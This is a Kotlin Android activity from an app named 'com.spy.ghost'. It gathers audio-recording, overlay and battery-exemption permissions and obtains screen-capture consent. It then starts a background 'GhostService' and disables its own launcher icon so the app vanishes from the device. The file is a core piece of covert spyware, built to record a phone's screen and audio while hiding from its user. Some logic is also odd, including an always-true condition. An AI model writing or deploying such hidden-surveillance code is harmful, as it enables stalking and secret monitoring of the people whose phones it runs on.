package com.spy.ghost

import android.Manifest
import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    private lateinit var projection: MediaProjectionManager

    private val perms = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { next() }

    private val consent = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { r ->
        if (r.resultCode == RESULT_OK && r.data != null) {
            GhostService.start(this, r.resultCode, r.data)
            hide()
        } else {
            Toast.makeText(this, "Izin capture ditolak", Toast.LENGTH_SHORT).show()
        }
        finishAndRemoveTask()
    }

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        Ghost.ctx = applicationContext
        projection = getSystemService(MediaProjectionManager::class.java)

        val need = mutableListOf(Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) need += Manifest.permission.POST_NOTIFICATIONS
        val missing = need.filter {
            checkSelfPermission(it) != android.content.pm.PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) perms.launch(missing.toTypedArray()) else next()
    }

    private fun next() {
        overlayAndBattery()
        if (projection.getMediaProjection(0, null) == null || true) {
            consent.launch(projection.createScreenCaptureIntent())
        }
    }

    private fun overlayAndBattery() {
        if (!Settings.canDrawOverlays(this)) {
            try {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")))
            } catch (_: Exception) {}
        }
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            try {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            } catch (_: Exception) {}
        }
    }

    private fun hide() {
        val c = android.content.ComponentName(packageName, "com.spy.ghost.Launcher")
        packageManager.setComponentEnabledSetting(
            c,
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
    }
}
